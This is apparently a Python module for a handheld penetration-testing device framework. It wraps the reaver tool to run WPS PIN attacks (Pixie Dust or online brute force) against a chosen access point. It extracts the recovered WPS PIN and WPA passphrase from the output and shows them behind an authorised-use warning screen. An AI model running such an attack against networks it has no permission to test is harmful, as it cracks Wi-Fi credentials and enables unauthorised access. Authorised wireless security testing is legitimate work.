import re
import threading
from typing import Any

from PIL import Image

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.display.theme import (
    STONE_700, SUCCESS, WARNING, ERROR, INFO,
)
from flint.ui.key_hints import render_key_hints, HINT_H
from flint.ui.screens.param_screen import ParamScreen, ParamDef

_HEADER_H = 18
_PAD_X = 4
_PAD_Y = 2
_ROW_H = 13

_WARN_LINES = [
    "AUTHORIZED USE ONLY",
    "",
    "Use only on networks you own",
    "or have explicit written",
    "permission to test.",
    "Unauthorized use is illegal.",
]

_PIN_RE = re.compile(r"WPS PIN[:\s]+['\"]?(\d{4,8})['\"]?", re.I)
_PSK_RE = re.compile(r"WPA PSK[:\s]+['\"]?(.+?)['\"]?\s*$", re.I)


@flint_tool
class WpsAttackTool(NavigationMixin):
    id = "wps_attack"
    name = "WPS Attack"
    category = "WiFi"
    icon = chr(0xF1EB)  # fa-wifi
    dependencies = [Dependency(name="reaver", required=True)]

    def __init__(self) -> None:
        self._running = False
        self._param_screen: ParamScreen | None = None
        self._ctx: Any = None
        self._found_pin = ""
        self._found_psk = ""
        self._error: str | None = None
        self._log_lines: list[str] = []
        self._lock = threading.Lock()

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._nav_init("WARN")
        self._running = False
        self._param_screen = None
        self._found_pin = ""
        self._found_psk = ""
        self._error = None
        self._log_lines = []

    def deinit(self, ctx: Any) -> None:
        self._running = False

    # ------------------------------------------------------------------
    # State transitions
    # ------------------------------------------------------------------

    def _enter_config(self, ctx: Any) -> None:
        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0mon"]
        default_iface = ifaces[0] if ifaces else "wlan0mon"
        self._param_screen = ParamScreen(
            title="WPS Attack",
            params=[
                ParamDef(
                    key="iface", label="Interface", type="iface",
                    default=default_iface, choices=ifaces,
                    description="Monitor-mode interface",
                ),
                ParamDef(
                    key="bssid", label="Target BSSID", type="string",
                    default="",
                    description="Target AP BSSID (required)",
                ),
                ParamDef(
                    key="channel", label="Channel", type="int",
                    default=1, min=1, max=165,
                    description="AP channel",
                ),
                ParamDef(
                    key="mode", label="Mode", type="enum",
                    default="pixie", choices=["pixie", "brute"],
                    description="pixie=Pixie Dust, brute=online brute-force",
                ),
            ],
        )
        self._nav_push("CONFIG")

    def _on_key_config(self, ctx: Any, key: str) -> None:
        if self._param_screen is None:
            return
        if key == "BACK":
            self._nav_pop()
            return
        result = self._param_screen.on_key(key)
        if result == "RUN":
            self._found_pin = ""
            self._found_psk = ""
            self._error = None
            self._log_lines = []
            self._running = True
            self._nav_push("STATUS")
            threading.Thread(target=self._attack_worker, daemon=True).start()

    def _on_key_status(self, ctx: Any, key: str) -> None:
        if key == "OK":
            self._running = False
        elif key in ("KEY1", "TAB") and not self._running:
            self._found_pin = ""
            self._found_psk = ""
            self._error = None
            self._log_lines = []
            self._running = True
            threading.Thread(target=self._attack_worker, daemon=True).start()
        elif key == "BACK" and not self._running:
            self._nav_pop()

    # ------------------------------------------------------------------
    # Attack worker (all blocking I/O here)
    # ------------------------------------------------------------------

    def _build_argv(self) -> list[str]:
        if self._param_screen is None:
            return []
        v = self._param_screen.values
        iface = str(v.get("iface", "wlan0mon"))
        bssid = str(v.get("bssid", "")).strip()
        channel = str(v.get("channel", 1))
        mode = str(v.get("mode", "pixie"))

        argv = ["reaver", "-i", iface, "-b", bssid, "-c", channel, "-vv"]
        if mode == "pixie":
            argv += ["-K", "1"]
        return argv

    def _parse_reaver_line(self, line: str) -> None:
        pin_m = _PIN_RE.search(line)
        if pin_m:
            self._found_pin = pin_m.group(1)
        psk_m = _PSK_RE.search(line)
        if psk_m:
            self._found_psk = psk_m.group(1)

    def _display_parser(self, line: str) -> str | None:
        if not line.strip():
            return None
        return line

    def _attack_worker(self) -> None:
        argv = self._build_argv()
        if not argv:
            self._error = "No parameters configured"
            self._running = False
            return
        try:
            # reaver streams output; sys_exec collects all at end — acceptable for ShellTool
            # pattern; for live streaming we call sys_exec once per attempt.
            code, out = self._ctx.hal.sys_exec(argv)
            for raw in out.splitlines():
                line = raw.strip()
                if not line:
                    continue
                self._parse_reaver_line(line)
                parsed = self._display_parser(line)
                if parsed:
                    with self._lock:
                        self._log_lines.append(parsed)
                        if len(self._log_lines) > 50:
                            self._log_lines = self._log_lines[-50:]
            if code != 0 and not self._found_pin and not self._found_psk:
                self._error = f"reaver exited {code}"
        except Exception as exc:
            self._error = str(exc)
        finally:
            self._running = False

    # ------------------------------------------------------------------
    # Render
    # ------------------------------------------------------------------

    def render(self, draw: ScaledDraw, img: Image.Image, theme=None) -> None:
        from flint.ui.theme import Theme
        _t = theme or Theme()
        draw.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)
        if self.current_view == "WARN":
            self._render_warn(draw, img, _t)
        elif self.current_view == "CONFIG":
            self._render_config(draw, img, _t)
        else:
            self._render_status(draw, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self.current_view == "WARN":
            if key == "OK":
                self._enter_config(ctx)
            elif key == "BACK":
                return self._nav_pop()
        elif self.current_view == "CONFIG":
            self._on_key_config(ctx, key)
        else:
            self._on_key_status(ctx, key)
        return None

    # ------------------------------------------------------------------
    # Render helpers
    # ------------------------------------------------------------------

    def _render_header(self, draw: ScaledDraw, img: Image.Image, title: str, _t) -> None:
        font = _default_font(_t.font_size_sm)
        draw.rectangle([(0, 0), (img.width, _HEADER_H)], fill=_t.status_bg)
        draw.line([(0, _HEADER_H), (img.width, _HEADER_H)], fill=_t.muted)
        draw.text((_PAD_X, 3), title, fill=_t.accent, font=font)

    def _render_warn(self, draw: ScaledDraw, img: Image.Image, _t) -> None:
        font = _default_font(_t.font_size_sm)
        self._render_header(draw, img, "WPS ATTACK", _t)
        y = _HEADER_H + _PAD_Y + 4
        for i, line in enumerate(_WARN_LINES):
            if not line:
                y += 6
                continue
            color = WARNING if i == 0 else _t.fg
            draw.text((_PAD_X, y), line, fill=color, font=font)
            y += _ROW_H
        render_key_hints(draw, img, [("OK", "I Understand"), ("BACK", "Exit")], text_color=_t.muted)

    def _render_config(self, draw: ScaledDraw, img: Image.Image, _t) -> None:
        self._render_header(draw, img, "WPS ATTACK", _t)
        if self._param_screen is not None:
            self._param_screen.render(draw, img, _t)

    def _render_status(self, draw: ScaledDraw, img: Image.Image, _t) -> None:
        font = _default_font(_t.font_size_sm)
        self._render_header(draw, img, "WPS ATTACK", _t)

        y = _HEADER_H + _PAD_Y + 4
        content_bottom = img.height - HINT_H - _PAD_Y

        # Status line
        if self._running:
            status_text, status_color = "RUNNING", INFO
        elif self._found_pin or self._found_psk:
            status_text, status_color = "SUCCESS", SUCCESS
        elif self._error:
            status_text, status_color = "FAILED", ERROR
        else:
            status_text, status_color = "STOPPED", _t.muted

        draw.text((_PAD_X, y), f"Status: {status_text}", fill=status_color, font=font)
        y += _ROW_H + 2

        # Credentials
        if self._found_pin:
            draw.text((_PAD_X, y), f"PIN: {self._found_pin}", fill=SUCCESS, font=font)
            y += _ROW_H
        if self._found_psk:
            draw.text((_PAD_X, y), f"PSK: {self._found_psk[:30]}", fill=SUCCESS, font=font)
            y += _ROW_H

        if self._error:
            draw.text((_PAD_X, y), f"ERR: {self._error[:44]}", fill=ERROR, font=font)
            y += _ROW_H

        # Live log — fill remaining space
        draw.line([(0, y), (img.width, y)], fill=STONE_700)
        y += 2
        with self._lock:
            lines = list(self._log_lines)
        rows_avail = max(0, (content_bottom - y) // _ROW_H)
        for line in lines[-rows_avail:]:
            if y + _ROW_H > content_bottom:
                break
            draw.text((_PAD_X, y), line[:52], fill=_t.muted, font=font)
            y += _ROW_H

        # Footer hints
        if self._running:
            hints = [("OK", "Stop")]
        elif self._found_pin or self._found_psk:
            hints = [("TAB", "Retry"), ("BACK", "Back")]
        else:
            hints = [("TAB", "Retry"), ("BACK", "Back")]
        render_key_hints(draw, img, hints, text_color=_t.muted)
